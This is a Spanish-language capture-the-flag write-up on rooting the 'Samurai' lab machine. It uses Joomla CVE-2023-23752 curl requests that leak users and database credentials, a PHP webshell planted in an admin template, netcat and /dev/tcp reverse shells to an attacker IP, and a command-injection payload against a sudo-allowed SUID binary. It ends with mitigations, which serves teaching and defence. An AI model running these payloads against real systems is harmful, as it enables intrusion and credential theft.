# Writeup: Samurai (HackSmarter — Fácil)

Samurai es una máquina **Fácil** que expone un servidor **Apache con Joomla 4.2.5** vulnerable a **CVE-2023-23752**, un fallo de control de acceso en la API REST que permite a usuarios no autenticados leer endpoints protegidos con `public=true`. La explotación filtra la lista de usuarios (incluido un Super User) y las credenciales de la base de datos en `configuration.php`. Con esas credenciales se accede al panel de administración de Joomla, donde se edita la plantilla `atum` para inyectar una webshell PHP y obtener ejecución de comandos como `www-data`. La enumeración post-explotación revela que `www-data` puede ejecutar `sudo /opt/backup/DbMaria`, un binario SUID que pasa el argumento del usuario a `mariadb-dump` a través de `system()` sin sanitizar, permitiendo una inyección de comandos que otorga **root**.

---

## Objetivo

Como parte de una prueba de penetración, tu equipo identificó un servidor web interesante. Tu tarea es enumerar el objetivo, establecer un foothold inicial y escalar privilegios a root.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -vv -Pn -n 10.0.23.2 -oG allPorts
```

**Resultado (extracto):**

```
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 62
80/tcp open  http    syn-ack ttl 62
```

Escaneo de servicios y versiones:

```bash
nmap -sVC -p 22,80 10.0.23.2 -oN targeted
```

**Resultado:**

```
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Samurai
|_http-server-header: Apache/2.4.52 (Ubuntu)
```

**Observaciones clave:**

- **SSH** en el puerto 22 con OpenSSH 8.9p1 sobre Ubuntu.
- **HTTP** en el puerto 80 con Apache 2.4.52 y título "Samurai".
- El servidor web solo muestra una imagen de un samurai sin funcionalidad aparente.

---

## Fase 2: Enumeración web

Fuzzing de directorios y archivos:

```bash
feroxbuster -u http://10.0.23.2
```

**Resultado (extracto):**

```
301      GET  http://10.0.23.2/api => http://10.0.23.2/api/
301      GET  http://10.0.23.2/assets => http://10.0.23.2/assets/
301      GET  http://10.0.23.2/modules => http://10.0.23.2/modules/
301      GET  http://10.0.23.2/includes => http://10.0.23.2/includes/
301      GET  http://10.0.23.2/language => http://10.0.23.2/language/
301      GET  http://10.0.23.2/administrator => http://10.0.23.2/administrator/
301      GET  http://10.0.23.2/templates => http://10.0.23.2/templates/
301      GET  http://10.0.23.2/plugins => http://10.0.23.2/plugins/
301      GET  http://10.0.23.2/components => http://10.0.23.2/components/
301      GET  http://10.0.23.2/layouts => http://10.0.23.2/layouts/
```

**Hallazgo:** la estructura de directorios (`administrator`, `components`, `modules`, `plugins`, `templates`, `language`) corresponde a **Joomla**. La ruta `/administrator/` redirige al panel de administración.

---

## Fase 3: Identificación de Joomla y versión

Enumeración con **Joomscan**:

```bash
joomscan -u http://10.0.23.2
```

**Resultado (extracto):**

```
[+] Detecting Joomla Version
[++] Joomla 4.2.5

[+] Core Joomla Vulnerability
[++] Target Joomla core is not vulnerable

[+] admin finder
[++] Admin page : http://10.0.23.2/administrator/

[+] Checking sensitive config.php.x file
[++] Readable config files are not found
```

**Hallazgo:** la versión es **Joomla 4.2.5**, vulnerable a **CVE-2023-23752**.

### 3.1 ¿Qué es CVE-2023-23752?

CVE-2023-23752 es una vulnerabilidad de **control de acceso inadecuado** en la API REST (webservice) de Joomla. Las versiones afectadas (4.0.0 a 4.2.7) no validan correctamente los permisos cuando se realizan peticiones a ciertos endpoints con el parámetro `public=true`, lo que hace que el sistema trate la solicitud como si fuera de un usuario anónimo con acceso "público" y **filtre información interna crítica**.

La información expuesta incluye:

- **Lista completa de usuarios registrados**: nombres, correos electrónicos y grupos a los que pertenecen.
- **Credenciales de la base de datos**: si el instalador de Joomla no se ha eliminado o endurecido, se pueden obtener el host, nombre de usuario, contraseña y nombre de la base de datos.

La causa raíz es que el endpoint `/api/index.php/v1/config/application` y `/api/index.php/v1/users` **no verifican el rol del solicitante** cuando `public=true` está presente, asumiendo incorrectamente que cualquier petición pública puede acceder a datos de configuración y usuarios.

---

## Fase 4: Explotación de CVE-2023-23752

### 4.1 Enumeración de usuarios

```bash
curl -s 'http://10.0.23.2/api/index.php/v1/users?public=true' | jq
```

**Resultado:**

```json
{
  "links": { "self": "http://10.0.23.2/api/index.php/v1/users?public=true" },
  "data": [
    {
      "type": "users",
      "id": "769",
      "attributes": {
        "id": 769,
        "name": "Oda",
        "username": "Miyamoto",
        "email": "oda@local.local",
        "block": 0,
        "sendEmail": 1,
        "registerDate": "2026-03-06 09:02:33",
        "lastvisitDate": null,
        "lastResetTime": null,
        "resetCount": 0,
        "group_count": 1,
        "group_names": "Super Users"
      }
    }
  ],
  "meta": { "total-pages": 1 }
}
```

**Hallazgo:** existe un único usuario, `Miyamoto` (nombre real "Oda"), perteneciente al grupo **`Super Users`**. Es la cuenta de administrador de Joomla.

### 4.2 Extracción de credenciales de la base de datos

```bash
curl -s 'http://10.0.23.2/api/index.php/v1/config/application?public=true' | jq
```

**Resultado (extracto):**

```json
{
  "type": "application",
  "id": "224",
  "attributes": {
    "user": "joomla425",
    "id": 224
  }
},
{
  "type": "application",
  "id": "224",
  "attributes": {
    "password": "Pa847word987@Joomla456",
    "id": 224
  }
}
```

**Hallazgo:** se han filtrado las credenciales de la base de datos: `joomla425:Pa847word987@Joomla456`.

---

## Fase 5: Acceso al panel de administración

Se probaron las credenciales filtradas (`joomla425:Pa847word987@Joomla456`) contra el panel de administración en `/administrator/` junto con el usuario `Miyamoto`. La autenticación fue exitosa, otorgando acceso como Super User.

**Hallazgo:** el usuario de base de datos `joomla425` y el usuario de Joomla `Miyamoto` comparten la misma contraseña (`Pa847word987@Joomla456`), lo que confirma la reutilización de credenciales entre la base de datos y la cuenta de administración del CMS.

---

## Fase 6: RCE vía edición de plantilla

Con acceso de Super User, se aprovecha la funcionalidad de edición de plantillas de Joomla para inyectar una webshell PHP.

**Pasos en el panel:**

1. **Sistema → Plantillas → Plantillas de administrador**.
2. Clic en **Templates** (abajo a la izquierda, bajo *Configuration*) para abrir el menú de plantillas.
3. Clic en el nombre de la plantilla **`atum`** bajo la columna *Template* → se abre la página *Templates: Customise*.
4. Clic en el archivo **`error.php`** para abrir el código fuente.

Se añade una línea PHP al inicio de `error.php`:

```php
<?php
if (isset($_REQUEST['cmd'])) { system($_REQUEST['cmd']); exit; }
```

El archivo completo queda así:

```php
<?php

/**
 * @package     Joomla.Administrator
 * @subpackage  Templates.Atum
 * @copyright   (C) 2017 Open Source Matters, Inc. <https://www.joomla.org>
 * @license     GNU General Public License version 2 or later; see LICENSE.txt
 * @since       4.0.0
 */
if (isset($_REQUEST['cmd'])) { system($_REQUEST['cmd']); exit; }

defined('_JEXEC') or die;

use Joomla\CMS\Factory;

/** @var \Joomla\CMS\Document\ErrorDocument $this */

// Authenticated versus guest have different displays
$user = Factory::getUser();

if ($user->guest) {
    require __DIR__ . '/error_login.php';
} else {
    require __DIR__ . '/error_full.php';
}
```

**Verificación de la ejecución:**

```bash
curl -G http://10.0.23.2/administrator/templates/atum/error.php --data-urlencode 'cmd=id'
```

**Resultado:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Hallazgo:** RCE confirmada. El servidor web ejecuta comandos como `www-data`.

---

## Fase 7: Foothold y enumeración post-explotación

Antes de obtener una reverse shell, se enumera el sistema con la webshell en busca de credenciales o rutas de escalada.

**Listado de `/var/www/`:**

```bash
curl -G http://10.0.23.2/administrator/templates/atum/error.php --data-urlencode 'cmd=ls /var/www/'
```

**Resultado:**

```
html
html.bak_2026-03-06_084923
user.txt
```

**Hallazgo:** la flag de usuario (`user.txt`) está en `/var/www/`, legible por `www-data`. No hay usuarios adicionales en el sistema además de `root` y `www-data`.

**Comprobación de sudoers:**

```bash
curl -G http://10.0.23.2/administrator/templates/atum/error.php --data-urlencode 'cmd=sudo -l'
```

**Resultado:**

```
Matching Defaults entries for www-data on streetcoder:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User www-data may run the following commands on streetcoder:
    (root) NOPASSWD: /opt/backup/DbMaria
```

**Hallazgo crítico:** `www-data` puede ejecutar `sudo /opt/backup/DbMaria` como **root sin contraseña**. Esta es la ruta de escalada.

**Reverse shell:**

```bash
curl -G http://10.0.23.2/administrator/templates/atum/error.php --data-urlencode 'cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.200.125.122 443 >/tmp/f'
```

**Listener en Kali:**

```bash
nc -nlvp 443
```

**Resultado:**

```
connect to [10.200.125.122] from (UNKNOWN) [10.0.23.2] 38514
sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Hallazgo:** shell interactiva como `www-data`.

---

## Fase 8: Escalada de privilegios — Análisis de `DbMaria`

### 8.1 Identificación del binario

```bash
file /opt/backup/DbMaria
```

**Resultado:**

```
/opt/backup/DbMaria: setuid ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=dfb0bf8319563ccca311f917b82f9ca0a051204f, for GNU/Linux 3.2.0, not stripped
```

**Hallazgo:** `DbMaria` es un binario **SUID** (bit `setuid` activo) compilado para x86-64, **no stripped** (conserva los símbolos). El bit SUID explica por qué `sudo` no es estrictamente necesario: el binario se ejecuta con los privilegios del propietario (root) independientemente del usuario que lo invoque. Sin embargo, `www-data` puede ejecutarlo vía `sudo` sin contraseña, lo que confirma que está diseñado para ejecutarse como root.

### 8.2 Análisis de strings

```bash
strings /opt/backup/DbMaria | head -50
```

**Resultado (extracto):**

```
__libc_start_main
system
setuid
snprintf
__stack_chk_fail
...
Usage: %s <database>
mariadb-dump --socket=/run/mysqld/mysqld.sock -u root %s > /tmp/backup.sql
...
DbMaria.c
```

**Análisis del binario:**

El binario contiene dos funciones clave de la libc:

- **`setuid`**: se usa para cambiar el UID efectivo a 0 (root) al inicio del programa. Esto es coherente con el bit SUID.
- **`system`**: se usa para ejecutar un comando del shell. **Esta es la vulnerabilidad**.
- **`snprintf`**: se usa para construir la cadena del comando.

La cadena `"Usage: %s <database>"` indica que el binario espera un argumento (el nombre de la base de datos). La cadena `"mariadb-dump --socket=/run/mysqld/mysqld.sock -u root %s > /tmp/backup.sql"` revela el comando que se construye con `snprintf` y se pasa a `system`:

```c
snprintf(cmd, sizeof(cmd),
         "mariadb-dump --socket=/run/mysqld/mysqld.sock -u root %s > /tmp/backup.sql",
         argv[1]);
system(cmd);
```

### 8.3 La vulnerabilidad: inyección de comandos en `system()`

El binario construye un comando de shell concatenando **el argumento del usuario** (`argv[1]`) directamente en la cadena que luego pasa a `system()`. `system()` ejecuta el string a través de `/bin/sh -c`, por lo que **cualquier metacaracter del shell** (`;`, `|`, `&`, `` ` ``, `$()`, etc.) en `argv[1]` se interpreta como parte del comando.

El binario no escapa ni valida `argv[1]` antes de concatenarlo. Esto es un ejemplo clásico de **OS command injection** en un binario SUID, que en este caso se ejecuta como root.

**Por qué `sudo` es el vector:** aunque `DbMaria` tiene el bit SUID, el propietario del archivo es root, así que ya se ejecutaría como root. Pero `www-data` no tiene permiso de ejecución directa sobre `/opt/backup/DbMaria` (probablemente el directorio `/opt/backup/` es `700 root:root`). El permiso `sudo NOPASSWD: /opt/backup/DbMaria` **permite a `www-data` ejecutarlo sin contraseña**, lo que resuelve el problema de acceso al directorio y activa el vector.

### 8.4 Explotación

El payload inyecta un comando adicional al `mariadb-dump` original. Como el binario se ejecuta como root, el comando inyectado también se ejecuta como root.

```bash
sudo /opt/backup/DbMaria 'test; /bin/bash -p #'
```

**Desglose del payload:**

- **`test`**: nombre de base de datos ficticio que se pasa a `mariadb-dump`. No existe, pero eso no importa porque el comando falla y el `;` corta la ejecución.
- **`;`**: separador de comandos del shell. Termina el `mariadb-dump` (que falla) y comienza un nuevo comando.
- **`/bin/bash -p`**: lanza una shell bash con el flag `-p` (privileged). **Este flag es crítico**: sin él, bash **dropea los privilegios** cuando detecta que el UID real (1000 o 33) es distinto del UID efectivo (0), por seguridad. Con `-p`, bash **mantiene el euid 0** y te deja una shell como root.
- **`#`**: comenta el resto de la cadena, que sería `> /tmp/backup.sql`. Sin el `#`, el shell intentaría redirigir la salida al archivo, lo cual es inocuo pero ensucia el output.

La cadena final que ejecuta `system()` es:

```
mariadb-dump --socket=/run/mysqld/mysqld.sock -u root test; /bin/bash -p # > /tmp/backup.sql
```

`/bin/sh -c` interpreta:

1. `mariadb-dump ... test` → falla con `Unknown database 'test'`.
2. `;` → separa.
3. `/bin/bash -p` → lanza shell con euid 0.
4. `# > /tmp/backup.sql` → comentario, ignorado.

**Resultado:**

```
/*M!999999\- enable the sandbox mode */ 
-- MariaDB dump 10.19  Distrib 10.6.23-MariaDB, for debian-linux-gnu (x86_64)
--
-- Host: localhost    Database: test
-- ------------------------------------------------------
-- Server version       10.6.23-MariaDB-0ubuntu0.22.04.1

...
mariadb-dump: Got error: 1049: "Unknown database 'test'" when selecting the database
root@streetcoder:/# id
uid=0(root) gid=0(root) groups=0(root)
```

**Hallazgo:** shell como **root**. La escalada está completa.

### 8.5 Alternativas de explotación

El mismo vector admite otras variantes si `bash -p` no estuviera disponible:

- **Lectura de archivos**: `sudo /opt/backup/DbMaria 'test; cat /etc/shadow > /tmp/shadow #'` → escritura de `/etc/shadow` en `/tmp/` legible por `www-data`.
- **Reverse shell**: `sudo /opt/backup/DbMaria 'test; bash -c "bash -i >& /dev/tcp/10.200.125.122/4444 0>&1" #'`.
- **Copia de binarios SUID**: `sudo /opt/backup/DbMaria 'test; cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash #'` → luego `/tmp/rootbash -p`.

Todas funcionan porque el binario se ejecuta como root y `system()` no distingue entre el comando legítimo y el inyectado.

### 8.6 Causa raíz y mitigación

**Causa raíz:** el binario usa `system()` para construir un comando de shell a partir de input del usuario sin sanitizar. `system()` pasa el string a `/bin/sh -c`, que interpreta **todos** los metacaracteres del shell. Cualquier `;`, `|`, `&`, backtick o `$()` en `argv[1]` se ejecuta.

**Mitigaciones:**

1. **No usar `system()` con input del usuario**. Usar `execve()` con un array de argumentos (`execve("/usr/bin/mariadb-dump", argv, envp)`), lo que evita la interpretación por el shell.
2. **Validar `argv[1]`** contra una allowlist de nombres de bases de datos válidos.
3. **Eliminar el bit SUID** si el binario no lo necesita (aquí sí lo necesita para acceder a `/run/mysqld/mysqld.sock` como root, pero eso debería resolverse con permisos de grupo o un socket accesible).
4. **Restringir `sudo`** a comandos que no acepten argumentos controlados por el usuario, o usar `sudo` con `NOEXEC`/`SETENV` apropiados.

---

## 📌 Conclusión

1. **Reconocimiento** → Apache 2.4.52 en el puerto 80, SSH en 22.
2. **Enumeración web** → estructura de directorios de Joomla, panel en `/administrator/`.
3. **Identificación** → Joomla 4.2.5, vulnerable a CVE-2023-23752.
4. **CVE-2023-23752** → `/api/index.php/v1/users?public=true` filtra el Super User `Miyamoto`; `/api/index.php/v1/config/application?public=true` filtra las credenciales de BD `joomla425:Pa847word987@Joomla456`.
5. **Acceso al panel** → las credenciales de BD funcionan también para el usuario `Miyamoto` (reutilización).
6. **RCE** → edición de `error.php` en la plantilla `atum` con una webshell PHP.
7. **Foothold** → shell como `www-data`, flag de usuario en `/var/www/user.txt`.
8. **Escalada** → `sudo /opt/backup/DbMaria 'test; /bin/bash -p #'` inyecta un comando en `system()` → **root**.

---

## 📚 Lecciones aprendidas

1. **CVE-2023-23752 expone usuarios y credenciales de BD sin autenticación**  
   Los endpoints `/api/index.php/v1/users?public=true` y `/api/index.php/v1/config/application?public=true` filtran datos críticos en Joomla 4.0.0–4.2.7. Actualizar a 4.2.8+ y eliminar el instalador tras el despliegue.

2. **La reutilización de credenciales entre BD y CMS es un riesgo**  
   El usuario `joomla425` y `Miyamoto` compartían contraseña. Usar contraseñas únicas por servicio y cuenta.

3. **La edición de plantillas en Joomla es RCE directa**  
   Un Super User puede inyectar PHP en cualquier plantilla. Restringir el acceso a `Sistema → Plantillas` y monitorizar cambios en archivos de plantilla.

4. **`system()` con input del usuario es OS command injection**  
   Cualquier binario que use `system()`, `popen()` o `exec()` con concatenación de strings es vulnerable. Usar `execve()` con arrays de argumentos.

5. **El flag `-p` en bash es obligatorio para retener privilegios SUID**  
   Sin `-p`, bash dropea el euid a ruid por seguridad. Con `-p`, mantiene el euid 0 y permite la escalada.

6. **Los binarios SUID deben auditarse con `strings` y `file`**  
   `file` confirma el bit SUID; `strings` revela funciones peligrosas (`system`, `popen`, `exec`) y comandos construidos dinámicamente. Cualquier binario SUID que llame a `system()` con input del usuario es un candidato a escalada.
